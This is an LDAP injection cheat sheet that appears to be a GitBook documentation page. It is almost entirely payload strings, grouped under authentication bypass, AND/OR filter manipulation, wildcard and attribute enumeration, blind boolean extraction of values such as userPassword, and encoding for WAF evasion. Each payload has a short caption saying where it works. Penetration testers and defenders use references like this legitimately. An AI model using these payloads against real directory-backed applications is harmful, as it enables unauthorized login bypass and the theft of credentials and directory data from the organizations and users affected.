---
title: "LDAP Injection Cheat Sheet: Filters, Payloads and Auth Bypass"
description: >-
  LDAP injection payloads for authentication filters, boolean manipulation, wildcard searches, attribute discovery and blind data extraction.
icon: address-book
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# LDAP Injection

## LDAP Injection — Filters & Search Values

{% hint style="info" %}
**What is LDAP Injection?**

LDAP injection occurs when input changes an LDAP search filter's syntax. A filter is a parenthesized expression with its own boolean operators and escaping rules; distinguished names use a different grammar. Wildcards in a value can widen a search even when input cannot break out of its containing filter.
{% endhint %}

<details open>

<summary>Authentication Bypass Filters</summary>

{% code title="Login forms where input is concatenated into a search filter like (uid=$user)" overflow="wrap" %}
```text
*)(uid=*))(|(uid=*
```
{% endcode %}

{% code title="Filters of form (&amp;(uid=$user)(userPassword=$pass))" overflow="wrap" %}
```text
*)(|(uid=*))
```
{% endcode %}

{% code title="OpenLDAP / RFC 4526-compliant servers; target a valid account such as admin" overflow="wrap" %}
```text
admin)(&)
```
{% endcode %}

{% code title="AND-joined filters where you know a valid username" overflow="wrap" %}
```text
admin)(!(&(1=0)
```
{% endcode %}

{% code title="Filters that test (userPassword=$pass) directly" overflow="wrap" %}
```text
*)(userPassword=*)
```
{% endcode %}

{% code title="Minimal/naive filters; quick first test for injectability" overflow="wrap" %}
```text
*
```
{% endcode %}

</details>

<details open>

<summary>AND / OR Filter Manipulation</summary>

{% code title="Search filter (&amp;(attr=$input)) — closing paren restores valid syntax" overflow="wrap" %}
```text
*)(|(objectClass=*
```
{% endcode %}

{% code title="AND-based filters; useful for dumping the directory" overflow="wrap" %}
```text
x)(&(objectClass=*)(objectClass=*
```
{% endcode %}

{% code title="Servers honoring RFC 4526 extensible match true/false filters" overflow="wrap" %}
```text
(&)
```
{% endcode %}

{% code title="OR-joined search filters where balanced parentheses are required" overflow="wrap" %}
```text
)(cn=*))(|(cn=*
```
{% endcode %}

{% code title="Backends in C/older libraries where %00 terminates the string" overflow="wrap" %}
```text
*))%00
```
{% endcode %}

{% code title="Initial detection of LDAP injection points" overflow="wrap" %}
```text
*()|%26'
```
{% endcode %}

</details>

<details open>

<summary>Wildcard &amp; Attribute Enumeration</summary>

{% code title="Any LDAP filter value; the core LDAP wildcard" overflow="wrap" %}
```text
*
```
{% endcode %}

{% code title="User/attribute discovery via response-count differences" overflow="wrap" %}
```text
a*
```
{% endcode %}

{% code title="Targeted enumeration of accounts or groups" overflow="wrap" %}
```text
*admin*
```
{% endcode %}

{% code title="Attribute-presence enumeration; swap mail for any attribute name" overflow="wrap" %}
```text
*)(mail=*)
```
{% endcode %}

{% code title="Misconfigured directories granting userPassword read access" overflow="wrap" %}
```text
*)(userPassword=*)
```
{% endcode %}

{% code title="Active Directory and standard inetOrgPerson schemas" overflow="wrap" %}
```text
*)(|(objectClass=user)(objectClass=person))
```
{% endcode %}

</details>

<details open>

<summary>Blind Boolean Extraction</summary>

{% code title="Blind LDAPi where only success/failure is observable; iterate per char" overflow="wrap" %}
```text
*)(uid=admin)(userPassword=a*
```
{% endcode %}

{% code title="Sequential brute-force of an attribute value via wildcard prefix" overflow="wrap" %}
```text
*)(uid=admin)(userPassword=ab*
```
{% endcode %}

{% code title="Exfiltrating arbitrary readable attributes blindly" overflow="wrap" %}
```text
admin)(description=S*)
```
{% endcode %}

{% code title="Faster blind extraction where ordering matching rules are supported" overflow="wrap" %}
```text
admin)(cn>=m)
```
{% endcode %}

{% code title="Servers supporting &lt;= ordering matches; speeds up blind dumps" overflow="wrap" %}
```text
admin)(cn<=m)
```
{% endcode %}

{% code title="Active Directory; verify attribute states without reading them directly" overflow="wrap" %}
```text
admin)(badPwdCount=0)
```
{% endcode %}

</details>

<details open>

<summary>Special Characters &amp; Encoding Notes</summary>

{% code title="Reference set of LDAP search-filter special characters" overflow="wrap" %}
```text
\28 \29 \2a \5c \00
```
{% endcode %}

{% code title="Web apps that URL-decode input prior to building the filter" overflow="wrap" %}
```text
%2a
```
{% endcode %}

{% code title="WAF/input-filter evasion on HTTP-fronted LDAP queries" overflow="wrap" %}
```text
%28%7c%28uid%3d%2a%29%29
```
{% endcode %}

{% code title="Probing escaping logic; \7c is the pipe character" overflow="wrap" %}
```text
\2a)(uid=\2a))(\7c(uid=\2a
```
{% endcode %}

{% code title="Inputs concatenated into a DN rather than a search filter" overflow="wrap" %}
```text
#dn
```
{% endcode %}

{% code title="When the application suffixes extra filter terms after user input" overflow="wrap" %}
```text
*)(objectClass=*))(&(objectClass=void
```
{% endcode %}

</details>
